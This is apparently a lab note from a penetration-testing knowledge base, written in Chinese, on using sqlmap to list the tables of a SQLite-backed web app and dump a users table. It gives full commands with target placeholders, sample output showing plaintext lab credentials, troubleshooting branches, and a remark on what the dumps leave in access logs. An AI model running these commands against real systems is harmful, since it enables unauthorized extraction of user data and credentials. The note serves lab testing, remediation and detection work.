# sqlmap 数据枚举（R-WEB-27）

- 适用系统与版本：实测 sqlmap 1.10.10#stable（Kali Rolling 2026.3）。
- 前提：已确认注入点可 UNION 查询（见 [sqlmap基础.md](sqlmap基础.md)）。
- 占位符：`<TARGET_IP>`、`<TARGET_PORT>`、`<VALUE>`、`<TABLE>`。
- 证据状态：靶场实测（`raw/run3.txt` 的 `sqlmap_tables`、`sqlmap_dump` 段）。

## 列出表

```bash
# --tables 枚举当前库表名；SQLite 没有库概念，--dbs 会提示只可用 --tables；--batch --flush-session 复用默认回答
sqlmap -u 'http://<TARGET_IP>:<TARGET_PORT>/search?q=<VALUE>' --batch --tables --output-dir=raw/sqlmap --flush-session </dev/null
```

实测输出：

```text
[INFO] fetching tables for database: 'SQLite_masterdb'
<current>
[2 tables]
+-------+
| notes |
| users |
+-------+
```

## 导出表内容

```bash
# --dump -T 表名：先列列再取行；CSV 与日志写入 --output-dir 下
sqlmap -u 'http://<TARGET_IP>:<TARGET_PORT>/search?q=<VALUE>' --batch --dump -T <TABLE> --output-dir=raw/sqlmap --flush-session </dev/null
```

实测输出（`-T users`）：

```text
Database: <current>
Table: users
[2 entries]
+----+-----------------+----------+----------+
| id | email           | password | username |
+----+-----------------+----------+----------+
| 1  | alice@lab.invalid | s3cr3t-a | alice  |
| 2  | bob@lab.invalid   | s3cr3t-b | bob    |
+----+-----------------+----------+----------+
[INFO] table ... dumped to CSV file '.../dump/SQLite_masterdb/users.csv'
```

判读：SQLite 下 `Database` 显示 `<current>`；导出的 CSV 在 `--output-dir` 指定目录中，写入文档前要脱敏真实凭据。口令是明文，说明应用没有口令哈希存储——这是修复建议的一部分。

## 失败输出与下一分支

- `--dbs` 报 `on SQLite it is not possible to enumerate databases (use only '--tables')`：改用 `--tables`。
- `--dump` 报列类型未知或大量 500：目标有过滤或注入点不稳定，检查响应变化再用 `--technique` 限定。
- 表名猜不到：先 `--tables`，再 `--dump-all` 需谨慎（请求多、易被发现）。

## 对应检测观测

- `--dump` 会产生大量按字符/按行请求；访问日志中出现密集的参数化请求序列。

## 来源与许可

- sqlmap 1.10.10 实测；SQLite 注入机制见 [SQL注入与参数绑定](../SQL注入与参数绑定/README.md)。
